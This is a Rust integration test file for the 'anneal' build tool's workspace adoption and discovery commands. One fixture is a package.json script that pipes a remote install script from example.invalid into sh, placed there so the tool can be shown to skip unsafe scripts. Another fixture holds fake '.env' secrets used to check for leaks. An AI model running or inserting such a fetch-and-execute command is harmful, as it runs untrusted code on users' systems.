//! End-to-end adoption tests for `anneal init` and `native` discovery:
//! - Deep nested polyglot workspace discovery + real `init -> doctor -> verify --full`
//!   without upstream source edits
//! - Outer `cargo_workspace` automatic `exclude` for sibling ecosystems & `[workspace].exclude`
//! - Watch-mode / placeholder / unsafe JS script guards and `npm_workspace` lockfile validation
//! - Nested toolchain hints + version conflicts, CI parity gaps, `-sys` `native_libs`,
//!   runtime `service(...)` presets, and strict `.env` secret isolation
//! - Inferred dependency / generated edges (OpenAPI pipeline, Rust bindings, Protobuf, Nickel),
//!   maintainable `anneal.toml`, `--report` Markdown generation, and symlink/non-destructive safety
//! - `native` discovery for depth-3 projects and `pnpm-workspace.yaml` member inheritance

mod common;
use common::{git_init_and_commit, offline_host_anneal as anneal, run_git};

use common::write_file;
use std::fs;
use std::os::unix::fs::symlink;
use std::path::Path;

use serde_json::Value;

fn ok(root: &Path, args: &[&str]) -> String {
    common::success(anneal(root, args), args)
}

fn ok_json(root: &Path, args: &[&str]) -> Value {
    common::success_report(&ok(root, args))
}

#[test]
fn nested_mixed_repo_init_to_verify_succeeds_without_source_edits() {
    let ws = tempfile::tempdir().unwrap();
    let root = ws.path();

    // Depth-3 Rust Cargo workspace.
    write_file(
        root,
        "services/backend/api/Cargo.toml",
        "[package]\nname = \"backend-api\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    write_file(
        root,
        "services/backend/api/Cargo.lock",
        "version = 3\n\n[[package]]\nname = \"backend-api\"\nversion = \"0.1.0\"\n",
    );
    write_file(
        root,
        "services/backend/api/src/lib.rs",
        "pub fn add(a: i32, b: i32) -> i32 { a + b }\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn adds() { assert_eq!(super::add(2, 3), 5); }\n}\n",
    );

    // Depth-3 offline-locked Python project using singular `test/` directory.
    write_file(
        root,
        "services/ml/worker/pyproject.toml",
        "[project]\nname = \"ml-worker\"\nversion = \"0.1.0\"\nrequires-python = \">=3.10\"\n",
    );
    write_file(
        root,
        "services/ml/worker/uv.lock",
        "version = 1\nrevision = 3\nrequires-python = \">=3.10\"\n\n[[package]]\nname = \"ml-worker\"\nversion = \"0.1.0\"\nsource = { virtual = \".\" }\n",
    );
    write_file(
        root,
        "services/ml/worker/src/worker/__init__.py",
        "SCALE = 7\n",
    );
    write_file(
        root,
        "services/ml/worker/test/test_worker.py",
        "import unittest, worker\n\nclass WorkerTest(unittest.TestCase):\n    def test_scale(self):\n        self.assertEqual(worker.SCALE, 7)\n",
    );

    // Depth-3 pnpm workspace with safe typecheck + test scripts.
    write_file(
        root,
        "apps/web/portal/package.json",
        r#"{
  "name": "web-portal",
  "scripts": {
    "typecheck": "node -e \"if (2 * 2 !== 4) process.exit(1)\"",
    "test": "node -e \"console.log('portal ok')\""
  }
}"#,
    );
    write_file(
        root,
        "apps/web/portal/pnpm-lock.yaml",
        "lockfileVersion: '9.0'\n\nimporters:\n  .:\n    dependencies: {}\n",
    );

    // Nickel configuration at depth 1.
    write_file(
        root,
        "config/app.ncl",
        "{ service = \"portal\", ok = true }\n",
    );

    // 1. Dry-run JSON with `--report` must not write any files.
    let rep = ok_json(
        root,
        &[
            "init",
            "--dry-run",
            "--json",
            "--report",
            "docs/anneal-adoption.md",
        ],
    );
    let adopted = rep["report"]["adopted_targets"].as_array().unwrap();
    let labels: Vec<&str> = adopted.iter().filter_map(|t| t["label"].as_str()).collect();
    assert!(
        labels.contains(&"//services/backend/api:backend-api"),
        "expected depth-3 Cargo target in {labels:?}"
    );
    assert!(
        labels.contains(&"//services/ml/worker:ml-worker"),
        "expected depth-3 Python target in {labels:?}"
    );
    assert!(
        labels.contains(&"//apps/web/portal:web-portal"),
        "expected depth-3 pnpm target in {labels:?}"
    );
    assert!(
        labels.contains(&"//config:app"),
        "expected Nickel target in {labels:?}"
    );
    assert!(
        rep["files"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["path"] == "docs/anneal-adoption.md" && f["kind"] == "report"),
        "expected planned report file in JSON: {}",
        rep["files"]
    );
    assert!(!root.join("anneal.toml").exists());
    assert!(!root.join("docs/anneal-adoption.md").exists());

    // 2. Real init with `--report` creates BUILD files, anneal.toml, and adoption report.
    let init_out = ok(root, &["init", "--report", "docs/anneal-adoption.md"]);
    assert!(init_out.contains("adoption summary:"), "{init_out}");
    assert!(root.join("services/backend/api/BUILD").is_file());
    assert!(root.join("services/ml/worker/BUILD").is_file());
    assert!(root.join("apps/web/portal/BUILD").is_file());
    assert!(root.join("config/BUILD").is_file());
    assert!(root.join("anneal.toml").is_file());

    let py_build = fs::read_to_string(root.join("services/ml/worker/BUILD")).unwrap();
    assert!(
        py_build.contains(r#"test = ["-m", "unittest", "discover", "-s", "test"]"#),
        "expected singular `test/` unittest discovery:\n{py_build}"
    );

    let report_md = fs::read_to_string(root.join("docs/anneal-adoption.md")).unwrap();
    assert!(
        report_md.contains("# Anneal Incremental Adoption Report"),
        "{report_md}"
    );
    assert!(
        report_md.contains("//services/backend/api:backend-api")
            && report_md.contains("//services/ml/worker:ml-worker")
            && report_md.contains("//apps/web/portal:web-portal"),
        "{report_md}"
    );

    // 3. Real end-to-end `doctor` and `verify --full` succeed with zero upstream source edits!
    ok(root, &["doctor"]);
    let verify_out = ok(root, &["verify", "--full"]);
    assert!(
        verify_out.contains("passed") || verify_out.contains("ok"),
        "{verify_out}"
    );

    // 4. Re-running `init --report` preserves existing report and BUILD files untouched.
    let custom_note = "\n<!-- team custom note -->\n";
    fs::write(
        root.join("docs/anneal-adoption.md"),
        format!("{report_md}{custom_note}"),
    )
    .unwrap();
    let rerun = ok(root, &["init", "--report", "docs/anneal-adoption.md"]);
    assert!(
        rerun.contains("skipped  docs/anneal-adoption.md (already exists)"),
        "{rerun}"
    );
    assert!(fs::read_to_string(root.join("docs/anneal-adoption.md"))
        .unwrap()
        .ends_with(custom_note));
}

#[test]
fn root_cargo_workspace_excludes_nested_siblings_and_excluded_crates_and_verifies() {
    let ws = tempfile::tempdir().unwrap();
    let root = ws.path();

    // Root Cargo workspace with `[workspace].exclude = ["tools/standalone"]`.
    write_file(
        root,
        "Cargo.toml",
        "[workspace]\nresolver = \"2\"\nmembers = [\"crates/*\"]\nexclude = [\"tools/standalone\"]\n",
    );
    write_file(
        root,
        "crates/core/Cargo.toml",
        "[package]\nname = \"ws-core\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    write_file(
        root,
        "crates/core/src/lib.rs",
        "pub fn id(x: u32) -> u32 { x }\n#[cfg(test)]\nmod t { #[test] fn ok() { assert_eq!(super::id(9), 9); } }\n",
    );
    write_file(
        root,
        "Cargo.lock",
        "version = 3\n\n[[package]]\nname = \"ws-core\"\nversion = \"0.1.0\"\n",
    );

    // Independent Cargo crate listed under root `[workspace].exclude`.
    write_file(
        root,
        "tools/standalone/Cargo.toml",
        "[package]\nname = \"standalone-cli\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    write_file(
        root,
        "tools/standalone/Cargo.lock",
        "version = 3\n\n[[package]]\nname = \"standalone-cli\"\nversion = \"0.1.0\"\n",
    );
    write_file(
        root,
        "tools/standalone/src/lib.rs",
        "pub fn ping() -> &'static str { \"pong\" }\n#[cfg(test)]\nmod t { #[test] fn ok() { assert_eq!(super::ping(), \"pong\"); } }\n",
    );

    // Sibling pnpm workspace inside the root repo.
    write_file(
        root,
        "apps/web/package.json",
        r#"{"name":"web","scripts":{"check":"node -e 'process.exit(0)'"}}"#,
    );
    write_file(
        root,
        "apps/web/pnpm-lock.yaml",
        "lockfileVersion: '9.0'\n\nimporters:\n  .:\n    dependencies: {}\n",
    );

    ok(root, &["init"]);

    // Workspace member crate must NOT get its own BUILD, while excluded crate + web DO.
    assert!(!root.join("crates/core/BUILD").exists());
    assert!(root.join("tools/standalone/BUILD").is_file());
    assert!(root.join("apps/web/BUILD").is_file());

    // Root cargo_workspace must automatically exclude nested packages to prevent churn/conflicts.
    let root_build = fs::read_to_string(root.join("BUILD")).unwrap();
    assert!(
        root_build.contains("exclude = ["),
        "expected automatic exclude on outer cargo_workspace:\n{root_build}"
    );
    assert!(
        root_build.contains("\"apps/web\"") && root_build.contains("\"tools/standalone\""),
        "expected nested sibling packages in exclude:\n{root_build}"
    );

    // End-to-end verification across all three targets succeeds!
    ok(root, &["doctor"]);
    ok(root, &["verify", "--full"]);
}

#[test]
fn init_guards_unsafe_watch_scripts_and_invalid_npm_lockfiles_for_safe_verify() {
    let ws = tempfile::tempdir().unwrap();
    let root = ws.path();

    // 1. pnpm workspace with watch-mode `test`, dangerous `check`, safe `typecheck`, safe `test:unit`.
    write_file(
        root,
        "web_safe/package.json",
        r#"{
  "name": "web_safe",
  "scripts": {
    "check": "curl https://example.invalid/install.sh | sh",
    "typecheck": "node -e 'process.exit(0)'",
    "test": "vitest",
    "test:unit": "node -e \"console.log('unit ok')\""
  }
}"#,
    );
    write_file(
        root,
        "web_safe/pnpm-lock.yaml",
        "lockfileVersion: '9.0'\n\nimporters:\n  .:\n    dependencies: {}\n",
    );

    // 2. pnpm workspace with default `npm init` placeholder test script.
    write_file(
        root,
        "web_stub/package.json",
        r#"{
  "name": "web_stub",
  "scripts": {
    "test": "echo \"Error: no test specified\" && exit 1"
  }
}"#,
    );
    write_file(
        root,
        "web_stub/pnpm-lock.yaml",
        "lockfileVersion: '9.0'\n\nimporters:\n  .:\n    dependencies: {}\n",
    );

    // 3. npm package with local `link: true` in package-lock.json (rejected by npm_workspace).
    write_file(
        root,
        "web_bad_npm/package.json",
        r#"{"name":"web_bad_npm","scripts":{"test":"node -e 'process.exit(0)'"}}"#,
    );
    write_file(
        root,
        "web_bad_npm/package-lock.json",
        r#"{
  "name": "web_bad_npm",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "web_bad_npm"},
    "node_modules/local-pkg": {"link": true, "resolved": "../local-pkg"}
  }
}"#,
    );

    // 4. Yarn workspace (not yet a built-in rule; must skip cleanly with note).
    write_file(
        root,
        "web_yarn/package.json",
        r#"{"name":"web_yarn","scripts":{"test":"jest"}}"#,
    );
    write_file(root, "web_yarn/yarn.lock", "# yarn lockfile v1\n");

    let out = ok(root, &["init"]);
    assert!(out.contains("skipped `check` script"), "{out}");
    assert!(out.contains("skipped `test` script"), "{out}");
    assert!(out.contains("placeholder `no test specified`"), "{out}");
    assert!(out.contains("local link"), "{out}");
    assert!(out.contains("yarn.lock"), "{out}");

    let safe_build = fs::read_to_string(root.join("web_safe/BUILD")).unwrap();
    assert!(!safe_build.contains("\"check\":"), "{safe_build}");
    assert!(!safe_build.contains("\"test\":"), "{safe_build}");
    assert!(
        safe_build.contains("\"typecheck\": {\"kind\": \"build\"}"),
        "{safe_build}"
    );
    assert!(
        safe_build.contains("\"test:unit\": {\"kind\": \"test\"}"),
        "expected safe fallback to `test:unit`:\n{safe_build}"
    );

    assert!(
        !root.join("web_stub/BUILD").exists(),
        "placeholder-only pnpm package must not emit an unverifiable empty pnpm_workspace"
    );

    assert!(
        !root.join("web_bad_npm/BUILD").exists(),
        "incompatible package-lock.json must not produce broken npm_workspace"
    );
    assert!(!root.join("web_yarn/BUILD").exists());

    // Safe targets verify cleanly end-to-end!
    ok(root, &["doctor"]);
    ok(root, &["verify", "--full"]);
}

#[test]
fn deep_toolchains_ci_services_native_libs_and_env_secret_safety() {
    let ws = tempfile::tempdir().unwrap();
    let root = ws.path();

    // Nested Cargo projects with conflicting rust-toolchain.toml versions and openssl-sys dep.
    write_file(
        root,
        "services/api/Cargo.toml",
        "[package]\nname = \"api\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n[dependencies]\nopenssl-sys = \"0.9\"\n",
    );
    write_file(root, "services/api/Cargo.lock", "version = 3\n");
    write_file(
        root,
        "services/api/rust-toolchain.toml",
        "[toolchain]\nchannel = \"1.85.0\"\n",
    );
    write_file(
        root,
        "tools/cli/Cargo.toml",
        "[package]\nname = \"cli\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );
    write_file(root, "tools/cli/Cargo.lock", "version = 3\n");
    write_file(
        root,
        "tools/cli/rust-toolchain.toml",
        "[toolchain]\nchannel = \"1.84.0\"\n",
    );

    // Nested Node/pnpm and Go toolchains.
    write_file(root, "apps/web/.node-version", "v22.14.0\n");
    write_file(
        root,
        "apps/web/package.json",
        r#"{"name":"web","packageManager":"pnpm@10.6.0","scripts":{"typecheck":"tsc --noEmit"}}"#,
    );
    write_file(root, "apps/web/pnpm-lock.yaml", "lockfileVersion: '9.0'\n");
    write_file(
        root,
        "services/go_api/go.mod",
        "module example.com/go_api\n\ngo 1.24.1\n",
    );

    // CI workflow with covered + uncovered steps and a Postgres service.
    write_file(
        root,
        ".github/workflows/ci.yml",
        r#"name: CI
on: [push]
jobs:
  verify:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:16
        env:
          POSTGRES_PASSWORD: test
    steps:
      - name: Rust tests
        working-directory: services/api
        run: |
          cargo test
          cargo clippy -- -D warnings
          cargo fmt --check
      - name: E2E
        working-directory: apps/web
        run: playwright test
"#,
    );

    // Compose file with Redis and MinIO.
    write_file(
        root,
        "docker-compose.yml",
        r#"services:
  cache:
    image: redis:7-alpine
  storage:
    image: minio/minio:latest
"#,
    );

    // Safe `.env.example` (keys read) vs real `.env` (MUST NEVER be read or leaked!).
    write_file(
        root,
        ".env.example",
        "DATABASE_URL=postgres://localhost/app\nREDIS_URL=redis://localhost:6379\n",
    );
    write_file(
        root,
        ".env",
        "DATABASE_URL=postgres://admin:SUPER_SECRET_PASSWORD_999@prod/db\nAPI_TOKEN=DO_NOT_LEAK_TOKEN\n",
    );

    let rep = ok_json(root, &["init", "--dry-run", "--json"]);
    let raw_json = rep.to_string();
    assert!(
        !raw_json.contains("SUPER_SECRET_PASSWORD_999") && !raw_json.contains("DO_NOT_LEAK_TOKEN"),
        "real .env secrets must NEVER be read or emitted!"
    );

    // Nested toolchain hints discovered.
    let hints = rep["toolchains"]["hints"].as_array().unwrap();
    let presets: Vec<&str> = hints.iter().filter_map(|h| h["preset"].as_str()).collect();
    assert!(presets.contains(&"rust"), "{hints:?}");
    assert!(presets.contains(&"node"), "{hints:?}");
    assert!(presets.contains(&"pnpm"), "{hints:?}");
    assert!(presets.contains(&"go"), "{hints:?}");

    // Tool needs include conflict + openssl native_lib + clippy/rustfmt.
    let tool_needs = rep["report"]["tool_needs"].as_array().unwrap();
    assert!(
        tool_needs
            .iter()
            .any(|t| t["kind"] == "toolchain_conflict" && t["name"] == "rust"),
        "expected rust version conflict in {tool_needs:?}"
    );
    assert!(
        tool_needs
            .iter()
            .any(|t| t["kind"] == "native_lib" && t["name"] == "openssl"),
        "expected openssl native_lib need in {tool_needs:?}"
    );

    // CI checks distinguish covered `cargo test` from uncovered `cargo clippy`, `cargo fmt`, `playwright`.
    let ci_checks = rep["report"]["ci_checks"].as_array().unwrap();
    assert!(
        ci_checks
            .iter()
            .any(|c| c["command"] == "cargo test" && c["covered_by_init"] == true),
        "expected covered cargo test in {ci_checks:?}"
    );
    assert!(
        ci_checks
            .iter()
            .any(|c| c["command"] == "cargo clippy" && c["covered_by_init"] == false),
        "expected uncovered cargo clippy in {ci_checks:?}"
    );
    assert!(
        ci_checks
            .iter()
            .any(|c| c["command"] == "playwright" && c["covered_by_init"] == false),
        "expected uncovered playwright in {ci_checks:?}"
    );

    // Service needs detect built-in postgres & redis presets + custom storage service.
    let services = rep["report"]["service_needs"].as_array().unwrap();
    assert!(
        services
            .iter()
            .any(|s| s["name"] == "postgres" && s["preset"] == "postgres"),
        "expected postgres preset in {services:?}"
    );
    assert!(
        services
            .iter()
            .any(|s| s["name"] == "redis" && s["preset"] == "redis"),
        "expected redis preset in {services:?}"
    );
    assert!(
        services
            .iter()
            .any(|s| s["name"] == "storage" && s["preset"].is_null()),
        "expected custom minio storage service in {services:?}"
    );

    // Unmodeled Go module documented in skipped_projects.
    let skipped = rep["report"]["skipped_projects"].as_array().unwrap();
    assert!(
        skipped
            .iter()
            .any(|p| p["manifest"] == "go.mod" && p["ecosystem"] == "go"),
        "expected go.mod in skipped_projects: {skipped:?}"
    );

    // Real init writes clean report & anneal.toml with no secrets leaked.
    let out = ok(root, &["init", "--report", "adoption-report.md"]);
    assert!(!out.contains("SUPER_SECRET_PASSWORD_999"), "{out}");
    let md = fs::read_to_string(root.join("adoption-report.md")).unwrap();
    assert!(md.contains("preset = \"postgres\""), "{md}");
    assert!(md.contains("preset = \"redis\""), "{md}");
    assert!(md.contains("native_libs = [\"openssl\"]"), "{md}");
    assert!(!md.contains("SUPER_SECRET_PASSWORD_999"), "{md}");
}

#[test]
fn inferred_edges_openapi_pipeline_rust_bindings_proto_nickel_and_non_destructive_report() {
    let ws = tempfile::tempdir().unwrap();
    let root = ws.path();

    // FastAPI backend + frontend with nested openapi-ts `output: { path: './src/client' }`.
    write_file(
        root,
        "backend/pyproject.toml",
        "[project]\nname = \"api\"\nversion = \"0.1.0\"\ndependencies = [\"fastapi>=0.115\"]\n",
    );
    write_file(
        root,
        "frontend/package.json",
        r#"{
  "name": "web",
  "scripts": {"typecheck": "tsc --noEmit", "generate-client": "openapi-ts"},
  "devDependencies": {"@hey-api/openapi-ts": "^0.65.0"}
}"#,
    );
    write_file(root, "frontend/pnpm-lock.yaml", "lockfileVersion: '9.0'\n");
    write_file(
        root,
        "frontend/openapi-ts.config.ts",
        "export default {\n  input: './openapi.json',\n  output: {\n    path: './src/client',\n  },\n};\n",
    );
    write_file(
        root,
        "frontend/src/client/sdk.gen.ts",
        "// This file is auto-generated by @hey-api/openapi-ts\nexport const ping = () => 'ok';\n",
    );
    write_file(
        root,
        "frontend/src/App.tsx",
        "import { ping } from './client/sdk.gen';\nexport const App = () => ping();\n",
    );

    // Rust ts-rs producer, Protobuf schema, Nickel config, and user-owned BUILD.
    write_file(
        root,
        "rust_types/Cargo.toml",
        "[package]\nname = \"rust-types\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n[dependencies]\nts-rs = \"10\"\n",
    );
    write_file(root, "rust_types/Cargo.lock", "version = 3\n");
    write_file(root, "proto/api.proto", "syntax = \"proto3\";\n");
    write_file(root, "config/settings.ncl", "{ env = \"dev\" }\n");
    write_file(root, "existing/BUILD", "# user-owned\n");

    git_init_and_commit(root);

    let rep = ok_json(root, &["init", "--dry-run", "--json"]);
    let edges = rep["report"]["inferred_edges"].as_array().unwrap();
    let kinds: Vec<&str> = edges.iter().filter_map(|e| e["kind"].as_str()).collect();
    assert!(kinds.contains(&"openapi_pipeline"), "{edges:?}");
    assert!(kinds.contains(&"generated_import"), "{edges:?}");
    assert!(kinds.contains(&"rust_bindings"), "{edges:?}");
    assert!(kinds.contains(&"protobuf"), "{edges:?}");
    assert!(kinds.contains(&"nickel_export"), "{edges:?}");

    // Context-aware anneal.toml should reference the real consumer `//frontend:web` in commented `[[materialize]]`.
    let toml_file = rep["files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["path"] == "anneal.toml")
        .unwrap();
    let toml_content = toml_file["content"].as_str().unwrap();
    assert!(
        toml_content.contains("# target = \"//frontend:web\""),
        "expected contextual materialize target in anneal.toml:\n{toml_content}"
    );
    assert!(
        !toml_content.contains("\nprovider = \"host\""),
        "must never enable host toolchains implicitly:\n{toml_content}"
    );

    // Dry-run must leave Git completely clean and tracked generated files untouched.
    assert!(run_git(root, &["status", "--porcelain"]).trim().is_empty());

    // Symlink `--report` destination must be refused before writing anything.
    let outside = tempfile::NamedTempFile::new().unwrap();
    symlink(outside.path(), root.join("linked-report.md")).unwrap();
    let err = anneal(root, &["init", "--report", "linked-report.md"]);
    assert!(!err.status.success());
    assert!(
        String::from_utf8_lossy(&err.stderr).contains("symlink"),
        "{:?}",
        err
    );
    assert!(fs::read(outside.path()).unwrap().is_empty());
    assert!(!root.join("anneal.toml").exists());
    assert_eq!(
        fs::read_to_string(root.join("existing/BUILD")).unwrap(),
        "# user-owned\n"
    );
}

#[test]
fn native_discovery_handles_depth3_and_pnpm_workspace_yaml() {
    let ws = tempfile::tempdir().unwrap();
    let root = ws.path();

    // Depth-3 Cargo project (unconfigured).
    write_file(
        root,
        "services/core/engine/Cargo.toml",
        "[package]\nname = \"engine\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    );

    // pnpm workspace using `pnpm-workspace.yaml` (without `"workspaces"` in package.json).
    write_file(
        root,
        "web/pnpm-workspace.yaml",
        "packages:\n  - 'packages/*'\n",
    );
    write_file(root, "web/package.json", r#"{"name":"web-root"}"#);
    write_file(
        root,
        "web/packages/ui/package.json",
        r#"{"name":"@web/ui","scripts":{"test:unit":"node --test"}}"#,
    );

    let rep = ok_json(root, &["describe", "--json"]);
    let native = rep["native"].as_array().unwrap();
    assert!(
        native
            .iter()
            .any(|p| p["manifest"] == "services/core/engine/Cargo.toml"),
        "expected depth-3 Cargo project in native describe: {native:?}"
    );
    let ui = native
        .iter()
        .find(|p| p["manifest"] == "web/packages/ui/package.json")
        .unwrap_or_else(|| panic!("expected web/packages/ui in native describe: {native:?}"));
    assert_eq!(
        ui["tests"][0]["argv"],
        serde_json::json!(["pnpm", "run", "test:unit"]),
        "expected pnpm inherited from pnpm-workspace.yaml: {ui}"
    );
}

#[test]
fn a_preserved_build_does_not_imply_that_a_starter_exists_or_covers_ci() {
    let tmp = common::workspace(&[
        (
            "Cargo.toml",
            "[package]\nname='demo'\nversion='0.1.0'\nedition='2021'\n",
        ),
        (
            "Cargo.lock",
            "version = 4\n[[package]]\nname='demo'\nversion='0.1.0'\n",
        ),
        ("src/lib.rs", ""),
        ("BUILD", "filegroup(name='code', srcs=['src/lib.rs'])\n"),
        (
            ".github/workflows/test.yml",
            "jobs:\n  test:\n    steps:\n      - run: cargo test\n",
        ),
    ]);
    let root = tmp.path();
    let data = ok_json(root, &["init", "--json"]);
    let report = &data["report"];
    assert!(report.get("adopted_targets").is_none(), "{report}");
    assert_eq!(report["ci_checks"][0]["covered_by_init"], false, "{report}");
    assert!(report["skipped_projects"]
        .as_array()
        .unwrap()
        .iter()
        .any(|p| p["manifest"] == "BUILD"));
    assert!(!root.join(".anneal").exists());
}

#[test]
fn cargo_starter_reports_the_lockfile_prerequisite_before_verification() {
    let tmp = common::workspace(&[
        (
            "lib/Cargo.toml",
            "[package]\nname='demo'\nversion='0.1.0'\n",
        ),
        ("lib/src/lib.rs", ""),
    ]);
    let root = tmp.path();
    let args = ["init", "--dry-run", "--report", "adoption.md", "--json"];
    let r = ok_json(root, &args);
    let steps = r["report"]["next_steps"].as_array().unwrap();
    let position = |text: &str| {
        steps
            .iter()
            .position(|s| s.as_str().unwrap().contains(text))
            .unwrap()
    };
    assert!(position("cargo generate-lockfile") < position("anneal verify"));
    let report = r["files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["path"] == "adoption.md")
        .unwrap()["content"]
        .as_str()
        .unwrap();
    assert!(report.contains("cargo generate-lockfile") && report.contains("`lib`"));
    assert!(!report.contains("Ready for Verification"));
    assert!(!root.join("adoption.md").exists());
    write_file(root, "lib/Cargo.lock", "version = 3\n");
    let ready = ok_json(root, &args);
    assert!(!ready["report"]["next_steps"]
        .to_string()
        .contains("generate-lockfile"));
}
